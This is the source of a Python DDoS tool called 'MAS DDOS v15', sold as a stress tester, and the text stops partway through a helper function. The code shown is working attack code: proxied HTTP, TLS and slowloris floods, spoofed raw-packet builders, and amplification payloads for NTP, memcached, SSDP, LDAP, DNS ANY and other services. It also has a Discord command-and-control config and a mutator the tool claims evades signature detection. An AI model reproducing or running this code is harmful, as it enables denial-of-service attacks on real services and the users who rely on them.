#!/usr/bin/env python3
"""
MAS DDOS v15  —  WORLD-CLASS STRESS TESTER  |  79+ VECTORS  |  PID ENGINE  |  HYDRA-CLASS UPGRADE
══════════════════════════════════════════════════════════════════════════════
NEW vs v14:
  • 17 NEW VECTORS — wscale, synrst, synfin, allflags, bgprst (TCP);
    udnsany, quicvn, udpfrag, gre, vxlan (UDP); icmte, icmun (ICMP);
    ardp, aplex, acoap, amdns, awsd, anfs, adnsany (AMP);
    keepalive, sslreneg, dtls, sip, ldap (L7)
  • PID GOVERNOR — Kp/Ki/Kd controller replaces step governor; faster ramp,
    zero overshoot, stabilises at exact CPU target
  • PROCESS WATCHDOG — dead flood workers auto-respawn every 2s
  • CPU AFFINITY PINNING — each worker pinned to a core (Linux)
  • PAYLOAD MUTATOR — 6 mutation modes scramble payload bytes per-send
    (xor, rotl, rotr, polyxor, shuffle_tail, nop_prefix) — kills sig detection
  • MULTI-TARGET — comma-separated IPs/-t ip1,ip2,ip3 CLI or GUI
  • CONFIG PROFILES — save/load named attack profiles (JSON)
  • CLI / HEADLESS — full argparse, run with no display on VPS
  • stealth + blitz2 combo modes
  • UNLIMITED MC NAMES — 400 base names + number suffixes + fully random
    fallback; custom name pool (.txt); GUI toggle for unlimited mode
  • All v14 features intact: proxy engine, MC bot swarm, domain DDOSer,
    bypass tab, 180-name base pool, chat spam, skin waste, storm mode
══════════════════════════════════════════════════════════════════════════════
Requires: Python 3.9+  |  psutil recommended  |  discord.py optional
          root/admin for ICMP and raw socket modes
proxy.txt format: one per line
  ip:port
  ip:port:username:password
  socks5://ip:port
  http://ip:port
  http://user:pass@ip:port
"""

# ══════════════════════════════════════════════════════════════════════════════
#  DISCORD C2 CONFIG
# ══════════════════════════════════════════════════════════════════════════════
USE_DISCORD_BOT = False
BOT_CONFIG = {
    "token":      "YOUR_BOT_TOKEN_HERE",
    "auth_ids":   {123456789012345678},
    "prefix":     "!",
    "channel_id": 0,
}

# ══════════════════════════════════════════════════════════════════════════════
#  GOVERNOR CONFIG
# ══════════════════════════════════════════════════════════════════════════════
GOV_CPU_TARGET  = 85
GOV_INTERVAL    = 3.0          # v15: tighter than v14's 4.0
GOV_STEP        = 1
GOV_MIN_PROC    = 1
GOV_RAMP_FAST   = True
# PID governor tuning (v15)
GOV_KP          = 0.4
GOV_KI          = 0.05
GOV_KD          = 0.1

# Payload mutator modes (v15)
MUTATE_MODES    = ["xor","rotl","rotr","polyxor","shuffle_tail","nop_prefix"]
MUTATE_ENABLED  = True

# Multi-target (v15)
MULTI_TARGETS: list = []   # filled by CLI or GUI

import argparse, collections, ctypes, errno as _errno, hashlib, ipaddress, json, math, multiprocessing
import os, queue, random, signal, socket, ssl, string, struct, sys
import threading, time, tkinter as tk
from tkinter import font as tkfont, ttk, filedialog, messagebox
from concurrent.futures import ThreadPoolExecutor
from urllib.parse import urlparse

try:
    import psutil; _PSUTIL = True
except ImportError:
    _PSUTIL = False

# ── limits ────────────────────────────────────────────────────────────────────
MAX_PAYLOAD  = 65507; MAX_WORKERS = 1024; MAX_DURATION = 86400
POOL_SZ      = 2048;  BURST_FLUSH = 1024; SOCK_POOL_N  = 8
SNDBUF       = 32*1024*1024; RCVBUF = 4*1024*1024

# ══════════════════════════════════════════════════════════════════════════════
#  THEME  —  MAS VOID  (deep black + electric orange identity)
# ══════════════════════════════════════════════════════════════════════════════
BG="#080808"; BG2="#0e0e0e"; BG3="#141414"; BG4="#1a1a1a"; BG5="#1f1f1f"
BORDER="#252525"; BORDER_HI="#333333"
ORANGE="#ff6a00"; ORANGE_HI="#ff8c00"; ORANGE_DIM="#cc5500"
RED="#c0392b"; RED_BRIGHT="#e74c3c"; RED_DIM="#8b0000"; NUKE_COL="#ff0033"
GREEN="#27ae60"; GREEN_BRIGHT="#2ecc71"; GREEN_ACID="#39ff14"
WHITE="#f0f0f0"; OFF_WHITE="#d0d0d0"; GREY_HI="#555555"; GREY="#333333"
CYAN="#00e5ff"; BLUE="#2979ff"; PURPLE="#d500f9"; PINK="#ff4081"
YELLOW="#ffd740"; AMBER="#ffab00"; GOLD="#ffb347"
BENCH_COL="#ff4400"; TLS_COL="#00cfff"; DNS_COL="#b388ff"
SLOW_COL="#ffd600"; ICMP_COL="#ff80ab"
ULTRA_COL="#ff00ff"; ULTRAPLUS_COL="#ff44ff"; MODE_COL="#00ffcc"
MC_GREEN="#5aff5a"; PLASMA="#ff003c"
PROXY_ON="#00e5ff"; PROXY_OFF="#555555"; PROXY_LIVE="#2ecc71"; PROXY_DEAD="#e74c3c"
PROXY_TEST="#ffd740"; ACID_GREEN = GREEN_ACID

FAKE_UAS=[
    b"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/125.0.0.0 Safari/537.36",
    b"Mozilla/5.0 (Linux; Android 14; Pixel 9) AppleWebKit/537.36 Chrome/124.0.0.0 Mobile",
    b"curl/8.8.0",b"python-requests/2.32.3",b"Go-http-client/2.0",
    b"Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15",
    b"Mozilla/5.0 (Macintosh; Intel Mac OS X 14_5) AppleWebKit/605.1.15 Safari/605.1.15",
    b"Mozilla/5.0 (X11; Linux x86_64; rv:127.0) Gecko/20100101 Firefox/127.0",
    b"Googlebot/2.1 (+http://www.google.com/bot.html)",
    b"Mozilla/5.0 (compatible; bingbot/2.0; +http://www.bing.com/bingbot.htm)",
]
FAKE_HOSTS=[b"cdn.cloudflare.com",b"ajax.googleapis.com",b"static.aws.example.com",b"d1.example.net"]

_log_queue: queue.Queue = queue.Queue(maxsize=8192)
def _log(msg,color=WHITE):
    try: _log_queue.put_nowait((msg,color))
    except queue.Full: pass

# ══════════════════════════════════════════════════════════════════════════════
#  PROXY ENGINE
# ══════════════════════════════════════════════════════════════════════════════
class ProxyEntry:
    """Single proxy — holds config, state, stats."""
    def __init__(self,host,port,kind="http",user=None,pw=None):
        self.host=host; self.port=port; self.kind=kind
        self.user=user; self.pw=pw
        self.enabled=True
        self.status="IDLE"   # IDLE / TESTING / LIVE / DEAD
        self.latency_ms=0.0
        self.packets_sent=0
        self.errors=0
        self._lock=threading.Lock()
        self._row_widgets={}  # filled by GUI

    @property
    def label(self):
        auth=f"{self.user}@" if self.user else ""
        return f"{self.kind.upper()}  {auth}{self.host}:{self.port}"

    def check(self,timeout=5.0)->bool:
        """Test if proxy can reach 1.1.1.1:80 via CONNECT or SOCKS5."""
        try:
            t0=time.monotonic()
            s=socket.create_connection((self.host,self.port),timeout=timeout)
            s.settimeout(timeout)
            if self.kind=="socks5":
                ok=self._socks5_handshake(s,"1.1.1.1",80)
            else:
                ok=self._http_connect(s,"1.1.1.1",80)
            lat=int((time.monotonic()-t0)*1000)
            s.close()
            if ok:
                with self._lock: self.latency_ms=lat; self.status="LIVE"
                return True
            with self._lock: self.status="DEAD"
            return False
        except Exception:
            with self._lock: self.status="DEAD"; self.latency_ms=0.0
            return False

    def _http_connect(self,sock,dst_host,dst_port)->bool:
        auth_hdr=b""
        if self.user:
            import base64
            cred=base64.b64encode(f"{self.user}:{self.pw or ''}".encode())
            auth_hdr=b"Proxy-Authorization: Basic "+cred+b"\r\n"
        req=(f"CONNECT {dst_host}:{dst_port} HTTP/1.1\r\n"
             f"Host: {dst_host}:{dst_port}\r\n").encode()+auth_hdr+b"\r\n"
        sock.sendall(req)
        resp=b""
        while b"\r\n\r\n" not in resp:
            chunk=sock.recv(512)
            if not chunk: return False
            resp+=chunk
        return b"200" in resp.split(b"\r\n")[0]

    def _socks5_handshake(self,sock,dst_host,dst_port)->bool:
        # greeting
        if self.user:
            sock.sendall(b"\x05\x02\x00\x02")
        else:
            sock.sendall(b"\x05\x01\x00")
        r=sock.recv(2)
        if len(r)<2 or r[0]!=5: return False
        method=r[1]
        if method==0xFF: return False
        if method==0x02:
            if not self.user: return False
            u=self.user.encode(); p=(self.pw or "").encode()
            sock.sendall(bytes([1,len(u)])+u+bytes([len(p)])+p)
            ar=sock.recv(2)
            if len(ar)<2 or ar[1]!=0: return False
        # connect request
        host_b=dst_host.encode()
        req=b"\x05\x01\x00\x03"+bytes([len(host_b)])+host_b+struct.pack("!H",dst_port)
        sock.sendall(req)
        resp=sock.recv(10)
        return len(resp)>=2 and resp[1]==0

    def open_tunnel(self,dst_host,dst_port,timeout=10.0):
        """Return a connected socket tunneled through this proxy to dst."""
        s=socket.create_connection((self.host,self.port),timeout=timeout)
        s.settimeout(timeout)
        try:
            if self.kind=="socks5":
                ok=self._socks5_handshake(s,dst_host,dst_port)
            else:
                ok=self._http_connect(s,dst_host,dst_port)
            if not ok:
                s.close(); return None
            return s
        except Exception:
            try: s.close()
            except: pass
            return None


def parse_proxy_line(line:str)->ProxyEntry|None:
    """Parse a proxy line into a ProxyEntry. Returns None if unparsable."""
    line=line.strip()
    if not line or line.startswith("#"): return None
    kind="http"
    user=pw=None
    # strip scheme
    if "://" in line:
        u=urlparse(line)
        kind=u.scheme.lower() if u.scheme else "http"
        if kind not in("http","https","socks5","socks4"): kind="http"
        host=u.hostname; port=u.port or (1080 if "socks" in kind else 8080)
        user=u.username; pw=u.password
        if not host: return None
        return ProxyEntry(host,int(port),kind,user,pw)
    # ip:port or ip:port:user:pass
    parts=line.split(":")
    if len(parts)<2: return None
    try:
        host=parts[0]; port=int(parts[1])
        user=parts[2] if len(parts)>2 else None
        pw=parts[3] if len(parts)>3 else None
        return ProxyEntry(host,port,kind,user,pw)
    except (ValueError,IndexError):
        return None


def load_proxy_file(path:str)->list:
    proxies=[]
    try:
        with open(path,"r",errors="ignore") as f:
            for ln in f:
                p=parse_proxy_line(ln)
                if p: proxies.append(p)
    except Exception as e:
        _log(f"[PROXY] load error: {e}",RED_BRIGHT)
    return proxies


class ProxyManager:
    """Global proxy list + checker."""
    def __init__(self):
        self._proxies: list[ProxyEntry] = []
        self._lock=threading.Lock()
        self._check_stop=threading.Event()
        self._check_thr=None

    def load(self,path:str):
        new=load_proxy_file(path)
        with self._lock: self._proxies=new
        _log(f"[PROXY] loaded {len(new)} proxies from {os.path.basename(path)}",PROXY_ON)
        return new

    def proxies(self)->list:
        with self._lock: return list(self._proxies)

    def enabled_proxies(self)->list:
        with self._lock: return [p for p in self._proxies if p.enabled]

    def live_proxies(self)->list:
        with self._lock: return [p for p in self._proxies if p.enabled and p.status=="LIVE"]

    def start_checker(self,interval=60.0):
        self._check_stop.clear()
        self._check_thr=threading.Thread(target=self._checker_loop,
                                          args=(interval,),daemon=True)
        self._check_thr.start()

    def stop_checker(self):
        self._check_stop.set()

    def _checker_loop(self,interval):
        while not self._check_stop.is_set():
            self.check_all()
            self._check_stop.wait(interval)

    def check_all(self,on_update=None):
        proxies=self.proxies()
        def _check_one(p):
            with self._lock:
                old=p.status; p.status="TESTING"
            if on_update: on_update(p)
            alive=p.check(timeout=5.0)
            if on_update: on_update(p)
            _log(f"[PROXY] {p.host}:{p.port} → {'LIVE '+str(p.latency_ms)+'ms' if alive else 'DEAD'}",
                 PROXY_LIVE if alive else PROXY_DEAD)
        with ThreadPoolExecutor(max_workers=min(len(proxies),64)) as ex:
            ex.map(_check_one,proxies)


PROXY_MGR=ProxyManager()


# ══════════════════════════════════════════════════════════════════════════════
#  PROXY FLOOD WORKERS
# ══════════════════════════════════════════════════════════════════════════════
def _proxy_http_flood_loop(proxy:ProxyEntry,dst_host,dst_port,stop:threading.Event):
    """HTTP flood through one proxy."""
    paths=[b"/",b"/index.php",b"/admin",b"/api/v1",b"/graphql",b"/.env",b"/wp-login.php"]
    while not stop.is_set():
        s=proxy.open_tunnel(dst_host,dst_port,timeout=8.0)
        if s is None:
            with proxy._lock: proxy.errors+=1
            time.sleep(0.1); continue
        try:
            s.settimeout(5.0)
            for _ in range(32):
                if stop.is_set(): break
                ua=random.choice(FAKE_UAS)
                path=random.choice(paths)
                if random.random()<0.4:
                    body=os.urandom(random.randint(64,2048))
                    req=(b"POST "+path+b" HTTP/1.1\r\nHost: "+dst_host.encode()+
                         b"\r\nUser-Agent: "+ua+b"\r\nContent-Length: "+str(len(body)).encode()+
                         b"\r\nContent-Type: application/json\r\nConnection: keep-alive\r\n\r\n"+body)
                else:
                    req=(b"GET "+path+b"?"+os.urandom(8).hex().encode()+
                         b" HTTP/1.1\r\nHost: "+dst_host.encode()+
                         b"\r\nUser-Agent: "+ua+b"\r\nAccept: */*\r\nConnection: keep-alive\r\n\r\n")
                s.sendall(req)
                with proxy._lock: proxy.packets_sent+=1
        except Exception:
            with proxy._lock: proxy.errors+=1
        finally:
            try: s.close()
            except: pass


def _proxy_tls_flood_loop(proxy:ProxyEntry,dst_host,dst_port,stop:threading.Event):
    """TLS handshake flood through one proxy."""
    ctx=ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
    try: ctx.set_ciphers("ALL:@SECLEVEL=0")
    except: pass
    while not stop.is_set():
        raw=proxy.open_tunnel(dst_host,dst_port,timeout=8.0)
        if raw is None:
            with proxy._lock: proxy.errors+=1
            time.sleep(0.1); continue
        try:
            raw.settimeout(5.0)
            tls=ctx.wrap_socket(raw,server_hostname=dst_host)
            ua=random.choice(FAKE_UAS)
            req=(b"GET / HTTP/1.1\r\nHost: "+dst_host.encode()+
                 b"\r\nUser-Agent: "+ua+b"\r\nConnection: close\r\n\r\n")
            tls.sendall(req)
            with proxy._lock: proxy.packets_sent+=1
        except Exception:
            with proxy._lock: proxy.errors+=1
        finally:
            try: raw.close()
            except: pass


def _proxy_slowloris_loop(proxy:ProxyEntry,dst_host,dst_port,stop:threading.Event,max_socks=50):
    """Slowloris through one proxy."""
    socks=[]
    def _open():
        s=proxy.open_tunnel(dst_host,dst_port,timeout=8.0)
        if s is None: return None
        try:
            s.settimeout(5.0)
            ua=random.choice(FAKE_UAS)
            partial=(b"GET /?"+os.urandom(6).hex().encode()+b" HTTP/1.1\r\nHost: "+
                     dst_host.encode()+b"\r\nUser-Agent: "+ua+b"\r\nAccept: */*\r\nX-Custom: "+
                     os.urandom(4).hex().encode())
            s.sendall(partial)
            with proxy._lock: proxy.packets_sent+=1
            return s
        except Exception:
            try: s.close()
            except: pass
            return None
    while len(socks)<max_socks and not stop.is_set():
        s=_open()
        if s: socks.append(s)
    while not stop.is_set():
        dead=[]
        for i,s in enumerate(socks):
            try:
                hdr=b"X-k-"+os.urandom(2).hex().encode()+b": "+os.urandom(4).hex().encode()+b"\r\n"
                s.sendall(hdr)
                with proxy._lock: proxy.packets_sent+=1
            except Exception: dead.append(i)
        for i in reversed(dead):
            try: socks[i].close()
            except: pass
            socks.pop(i)
            if not stop.is_set():
                s=_open()
                if s: socks.append(s)
        stop.wait(10.0)
    for s in socks:
        try: s.close()
        except: pass


PROXY_FLOOD_MODES={
    "http": _proxy_http_flood_loop,
    "tls":  _proxy_tls_flood_loop,
    "slow": _proxy_slowloris_loop,
}


def run_proxy_flood(dst_host,dst_port,mode,threads_per_proxy,stop_ev:threading.Event,on_tick=None):
    """Launch flood through all enabled proxies simultaneously."""
    proxies=PROXY_MGR.enabled_proxies()
    if not proxies:
        _log("[PROXY] no enabled proxies — load proxy.txt first",RED_BRIGHT); return
    fn=PROXY_FLOOD_MODES.get(mode,_proxy_http_flood_loop)
    all_threads=[]
    for px in proxies:
        for _ in range(threads_per_proxy):
            t=threading.Thread(target=fn,args=(px,dst_host,dst_port,stop_ev),daemon=True)
            t.start(); all_threads.append(t)
    _log(f"[PROXY] {len(proxies)} proxies × {threads_per_proxy} threads = {len(all_threads)} total → {dst_host}:{dst_port} [{mode.upper()}]",PROXY_ON)
    t0=time.monotonic()
    while not stop_ev.is_set():
        time.sleep(1.0)
        if on_tick:
            total_pkts=sum(p.packets_sent for p in proxies)
            total_err=sum(p.errors for p in proxies)
            live=sum(1 for p in proxies if p.status=="LIVE")
            on_tick(time.monotonic()-t0,total_pkts,total_err,live,len(proxies))


# ══════════════════════════════════════════════════════════════════════════════
#  MULTIPROCESS SHARED COUNTERS  (unchanged from v10)
# ══════════════════════════════════════════════════════════════════════════════
_mp_sent=_mp_bytes=_mp_drop=_mp_lat_sum=_mp_lat_cnt=_mp_lat_min=_mp_lat_max=None
_thr_sent=_thr_bytes=_thr_drop=_thr_lsum=_thr_lcnt=_thr_lmin=_thr_lmax=0

def _inc(s=0,b=0,d=0,lat_us=0):
    global _thr_sent,_thr_bytes,_thr_drop,_thr_lsum,_thr_lcnt,_thr_lmin,_thr_lmax
    _thr_sent+=s;_thr_bytes+=b;_thr_drop+=d
    if lat_us>0:
        _thr_lsum+=lat_us;_thr_lcnt+=1
        if _thr_lmin==0 or lat_us<_thr_lmin: _thr_lmin=lat_us
        if lat_us>_thr_lmax: _thr_lmax=lat_us

def _flush():
    global _thr_sent,_thr_bytes,_thr_drop,_thr_lsum,_thr_lcnt,_thr_lmin,_thr_lmax
    if _mp_sent is None: return
    with _mp_sent.get_lock():    _mp_sent.value    +=_thr_sent
    with _mp_bytes.get_lock():   _mp_bytes.value   +=_thr_bytes
    with _mp_drop.get_lock():    _mp_drop.value    +=_thr_drop
    with _mp_lat_sum.get_lock(): _mp_lat_sum.value +=_thr_lsum
    with _mp_lat_cnt.get_lock(): _mp_lat_cnt.value +=_thr_lcnt
    if _thr_lmin>0:
        with _mp_lat_min.get_lock():
            if _mp_lat_min.value==0 or _thr_lmin<_mp_lat_min.value: _mp_lat_min.value=_thr_lmin
    if _thr_lmax>0:
        with _mp_lat_max.get_lock():
            if _thr_lmax>_mp_lat_max.value: _mp_lat_max.value=_thr_lmax
    _thr_sent=_thr_bytes=_thr_drop=_thr_lsum=_thr_lcnt=_thr_lmin=_thr_lmax=0

def _snap_mp():
    if _mp_sent is None: return 0,0,0,0,0,0,0
    return (_mp_sent.value,_mp_bytes.value,_mp_drop.value,
            _mp_lat_min.value,_mp_lat_max.value,_mp_lat_cnt.value,_mp_lat_sum.value)

def _new_mp_counters():
    return (multiprocessing.Value("Q",0),multiprocessing.Value("Q",0),
            multiprocessing.Value("Q",0),multiprocessing.Value("Q",0),
            multiprocessing.Value("Q",0),multiprocessing.Value("Q",0),
            multiprocessing.Value("Q",0))

_MAX_THREADS=4096
_tl_sent =(ctypes.c_uint64*_MAX_THREADS)()
_tl_bytes=(ctypes.c_uint64*_MAX_THREADS)()
_tl_drop =(ctypes.c_uint64*_MAX_THREADS)()
_tl_lsum =(ctypes.c_uint64*_MAX_THREADS)()
_tl_lcnt =(ctypes.c_uint64*_MAX_THREADS)()
_tl_lmin =(ctypes.c_uint64*_MAX_THREADS)()
_tl_lmax =(ctypes.c_uint64*_MAX_THREADS)()
_tid_counter=0; _tid_lock=threading.Lock()
def _alloc_tid():
    global _tid_counter
    with _tid_lock:
        t=_tid_counter; _tid_counter=(_tid_counter+1)%_MAX_THREADS; return t
def _snap_tl():
    s=b=d=ls=lc=lmin=lmax=0
    for i in range(_tid_counter if _tid_counter>0 else _MAX_THREADS):
        s+=_tl_sent[i];b+=_tl_bytes[i];d+=_tl_drop[i]
        ls+=_tl_lsum[i];lc+=_tl_lcnt[i]
        v=_tl_lmin[i]
        if v and(lmin==0 or v<lmin): lmin=v
        v=_tl_lmax[i]
        if v>lmax: lmax=v
    return s,b,d,ls,lc,lmin,lmax
def _reset_tl():
    for i in range(_MAX_THREADS):
        _tl_sent[i]=_tl_bytes[i]=_tl_drop[i]=0
        _tl_lsum[i]=_tl_lcnt[i]=_tl_lmin[i]=_tl_lmax[i]=0
    global _tid_counter
    with _tid_lock: _tid_counter=0

_bot_count=0; _bot_lock=threading.Lock()
def _bot_up():
    global _bot_count
    with _bot_lock: _bot_count+=1
def _bot_dn():
    global _bot_count
    with _bot_lock: _bot_count=max(0,_bot_count-1)
def _bots():
    with _bot_lock: return _bot_count

_active_stop_ev=None
def _request_stop():
    if _active_stop_ev is not None: _active_stop_ev.set()

# ── helpers ───────────────────────────────────────────────────────────────────
_RESERVED=[ipaddress.ip_network(n) for n in(
    "0.0.0.0/8","10.0.0.0/8","100.64.0.0/10","127.0.0.0/8",
    "169.254.0.0/16","172.16.0.0/12","192.168.0.0/16",
    "224.0.0.0/4","240.0.0.0/4","255.255.255.255/32")]

def rand_ip()->str:
    while True:
        ip=f"{random.randint(1,223)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}"
        a=ipaddress.ip_address(ip)
        if not any(a in n for n in _RESERVED): return ip
def rand_ttl()->int: return random.choice([32,64,128,255])
def rand_port()->int: return random.randint(1024,65535)

def resolve_domain(target:str)->str:
    try:
        ipaddress.ip_address(target.split("%",1)[0]); return target
    except ValueError: pass
    try: return socket.gethostbyname(target)
    except Exception: return target

def _parse_v(ip):
    o=ipaddress.ip_address(ip.split("%",1)[0])
    return o.version,(socket.AF_INET if o.version==4 else socket.AF_INET6)

def _dest(ip,port,v):
    return (ip,port) if v==4 else (ip.split("%",1)[0],port,0,0)

def _make_sock(fam,kind,sndbuf=SNDBUF,rcvbuf=RCVBUF):
    s=socket.socket(fam,kind)
    for opt,val in((socket.SO_SNDBUF,sndbuf),(socket.SO_RCVBUF,rcvbuf)):
        try: s.setsockopt(socket.SOL_SOCKET,opt,val)
        except OSError: pass
    try: s.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1)
    except OSError: pass
    if kind==socket.SOCK_STREAM:
        try: s.setsockopt(socket.IPPROTO_TCP,socket.TCP_NODELAY,1)
        except OSError: pass
    return s

def _rand_pool(psz,count=POOL_SZ):
    n=1
    while n<count: n<<=1
    return [os.urandom(psz) for _ in range(n)],n-1

# ── checksums & raw builders ──────────────────────────────────────────────────
def cksum(data:bytes)->int:
    if len(data)%2: data+=b'\x00'
    s=sum((data[i]<<8)+data[i+1] for i in range(0,len(data),2))
    while s>>16: s=(s&0xFFFF)+(s>>16)
    return ~s&0xFFFF

def mk_ip(src,dst,proto,payload_len,ttl=64)->bytes:
    ver_ihl=(4<<4)|5; total=20+payload_len; fid=random.randint(0,65535)
    hdr=struct.pack("!BBHHHBBH4s4s",ver_ihl,0,total,fid,0,ttl,proto,0,
                    socket.inet_aton(src),socket.inet_aton(dst))
    chk=cksum(hdr)
    return struct.pack("!BBHHHBBH4s4s",ver_ihl,0,total,fid,0,ttl,proto,chk,
                       socket.inet_aton(src),socket.inet_aton(dst))

def mk_tcp(si,di,sp,dp,seq,ack_n,flags,payload,win=65535)->bytes:
    doff=5<<4; tcp_len=20+len(payload)
    pseudo=struct.pack("!4s4sBBH",socket.inet_aton(si),socket.inet_aton(di),0,6,tcp_len)
    tmp=struct.pack("!HHIIBBHHH",sp,dp,seq,ack_n,doff,flags,win,0,0)
    chk=cksum(pseudo+tmp+payload)
    return struct.pack("!HHIIBBHHH",sp,dp,seq,ack_n,doff,flags,win,chk,0)+payload

def mk_udp(si,di,sp,dp,payload)->bytes:
    ln=8+len(payload)
    pseudo=struct.pack("!4s4sBBH",socket.inet_aton(si),socket.inet_aton(di),0,17,ln)
    tmp=struct.pack("!HHHH",sp,dp,ln,0); chk=cksum(pseudo+tmp+payload)
    return struct.pack("!HHHH",sp,dp,ln,chk)

def mk_icmp(type_,code,payload,id_=0,seq=0)->bytes:
    if type_ in(8,13,15,17):
        raw=struct.pack("!BBH",type_,code,0)+struct.pack("!HH",id_,seq)+payload
        chk=cksum(raw); return struct.pack("!BBHHH",type_,code,chk,id_,seq)+payload
    raw=struct.pack("!BBH",type_,code,0)+payload; chk=cksum(raw)
    return struct.pack("!BBH",type_,code,chk)+payload

class PayloadPool:
    def __init__(self,count=512):
        self._pool=[os.urandom(MAX_PAYLOAD) for _ in range(count)]
        self._count=count; self._idx=0
    def get(self,size=1024)->bytes:
        p=self._pool[self._idx%self._count]; self._idx+=1; return p[:max(0,min(size,MAX_PAYLOAD))]
    def rand(self,lo=64,hi=1024)->bytes: return self.get(random.randint(lo,hi))
    def dns_query(self)->bytes:
        sub=hashlib.md5(os.urandom(4)).hexdigest()[:12]; txid=random.randint(0,65535)
        hdr=struct.pack("!HHHHHH",txid,0x0100,1,0,0,0); label=sub.encode()
        name=bytes([len(label)])+label+b'\x07example\x03com\x00'
        return hdr+name+struct.pack("!HH",255,1)
    def ntp_monlist(self)->bytes: return b'\x17\x00\x03\x2a'+b'\x00'*4
    def snmp_getbulk(self)->bytes:
        c=b'public'; oid=b'\x30\x82\x00\x1d\x06\x08\x2b\x06\x01\x02\x01\x01\x01\x00\x05\x00'
        pdu=b'\xa5\x1e'+b'\x02\x01\x00'*3+b'\x02\x01\x0a'+b'\x30\x0e'+oid
        inner=b'\x02\x01\x01'+b'\x04'+bytes([len(c)])+c+pdu
        return b'\x30'+bytes([len(inner)+2])+inner
    def memcached_stats(self)->bytes: return b'\x00\x01\x00\x00\x00\x01\x00\x00stats\r\n'
    def chargen_trigger(self)->bytes: return os.urandom(1)
    def ssdp_msearch(self)->bytes:
        return b"M-SEARCH * HTTP/1.1\r\nHOST:239.255.255.250:1900\r\nMAN:\"ssdp:discover\"\r\nMX:1\r\nST:ssdp:all\r\n\r\n"
    def ldap_searchreq(self)->bytes:
        return(b'\x30\x25\x02\x01\x01\x63\x20\x04\x00\x0a\x01\x00\x0a\x01\x00'
               b'\x02\x01\x00\x02\x01\x00\x01\x01\x00\x87\x0b\x6f\x62\x6a\x65\x63\x74\x43\x6c\x61\x73\x73\x30\x00')
    def quic_initial(self)->bytes:
        dcid=os.urandom(8); scid=os.urandom(8)
        hdr=bytes([0xc0])+b'\x00\x00\x00\x01'+bytes([len(dcid)])+dcid+bytes([len(scid)])+scid+b'\x00'
        return hdr+os.urandom(1162)
    def quic_vneg(self)->bytes:
        """QUIC Version Negotiation packet — triggers renegotiation loop."""
        dcid=os.urandom(random.randint(8,20)); scid=os.urandom(random.randint(8,20))
        # Supported versions: a list of fake + real ones to confuse the endpoint
        versions=struct.pack("!IIII",0xfaceb002,0x00000001,0xff00001d,0x1a2a3a4a)
        hdr=(bytes([0x80])+b'\x00\x00\x00\x00'+
             bytes([len(dcid)])+dcid+bytes([len(scid)])+scid)
        return hdr+versions
    def ws_handshake(self,host:str)->bytes:
        key=hashlib.b64encode(os.urandom(16)).decode()
        return(f"GET / HTTP/1.1\r\nHost: {host}\r\nUpgrade: websocket\r\nConnection: Upgrade\r\n"
               f"Sec-WebSocket-Key: {key}\r\nSec-WebSocket-Version: 13\r\n\r\n").encode()
    def dns_any_query(self)->bytes:
        """DNS ANY (QTYPE=255) query — higher amplification ratio."""
        sub=hashlib.md5(os.urandom(4)).hexdigest()[:8]; txid=random.randint(0,65535)
        hdr=struct.pack("!HHHHHH",txid,0x0100,1,0,0,0); label=sub.encode()
        name=bytes([len(label)])+label+b'\x07example\x03com\x00'
        return hdr+name+struct.pack("!HH",255,1)   # QTYPE=ANY(255), QCLASS=IN(1)
    def rdp_probe(self)->bytes:
        """RDP UDP probe — triggers ~86× amplified response from MS-RDPUDP."""
        return b'\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00'
    def plex_probe(self)->bytes:
        """Plex PMSV2 probe — triggers ~5300× amplified response."""
        return b'\x00\x00\x27\x10\x00\x00\x00\x00'   # PMSV2 handshake
    def coap_discover(self)->bytes:
        """CoAP multicast discovery — triggers ~34× response."""
        tkl=random.randint(1,4); token=os.urandom(tkl)
        # Ver=1, T=Non-confirmable(1), Code=0.05 GET, MsgID=random
        hdr=struct.pack("!BBH",(1<<6)|(1<<4)|tkl,1,random.randint(0,65535))
        # Uri-Path: .well-known/core
        opts=(b'\xb5.well'   # option delta=11 (Uri-Path), length=5
              b'\x06-known'  # delta=0, length=6 (continuation bad parse ok)
              b'\x04core')   # delta=0, length=4
        return hdr+token+opts
    def mdns_query(self)->bytes:
        """mDNS service discovery query."""
        txid=0; flags=0; label=b'_services'
        name=bytes([len(label)])+label+b'\x09_dns-sd\x04_udp\x05local\x00'
        return struct.pack("!HHHHHH",txid,flags,1,0,0,0)+name+struct.pack("!HH",12,1)
    def wsd_probe(self)->bytes:
        """WS-Discovery probe — triggers ~190× response from Windows/IoT devices."""
        uid="urn:uuid:"+"-".join([hashlib.md5(os.urandom(4)).hexdigest()[:s]
                                   for s in [8,4,4,4,12]])
        return (f'<?xml version="1.0" encoding="UTF-8"?><Envelope xmlns="http://www.w3.org/2003/05/soap-envelope" xmlns:a="http://schemas.xmlsoap.org/ws/2004/08/addressing" xmlns:d="http://schemas.xmlsoap.org/ws/2005/04/discovery"><Header><a:Action>http://schemas.xmlsoap.org/ws/2005/04/discovery/Probe</a:Action><a:MessageID>{uid}</a:MessageID><a:To>urn:schemas-xmlsoap-org:ws:2005:04:discovery</a:To></Header><Body><d:Probe><d:Types/></d:Probe></Body></Envelope>').encode()
    def nfs_probe(self)->bytes:
        """NFS portmapper probe (port 111) — triggers variable amplification."""
        xid=random.randint(0,0xFFFFFFFF)
        return struct.pack("!IIIIII",xid,0,2,100000,2,0)+b'\x00'*16

POOL=PayloadPool(512)

# ══════════════════════════════════════════════════════════════════════════════
#  RAW/AMP PACKET FACTORIES  (unchanged from v10)
# ══════════════════════════════════════════════════════════════════════════════
def _hraw_sock():
    s=socket.socket(socket.AF_INET,socket.SOCK_RAW,socket.IPPROTO_RAW)
    s.setsockopt(socket.IPPROTO_IP,socket.IP_HDRINCL,1)
    for sz in(16*1024*1024,8*1024*1024,4*1024*1024):
        try: s.setsockopt(socket.SOL_SOCKET,socket.SO_SNDBUF,sz); break
        except OSError: continue
    s.setblocking(False); return s

def _hudp_sock():
    s=socket.socket(socket.AF_INET,socket.SOCK_DGRAM)
    for sz in(16*1024*1024,8*1024*1024):
        try: s.setsockopt(socket.SOL_SOCKET,socket.SO_SNDBUF,sz); break
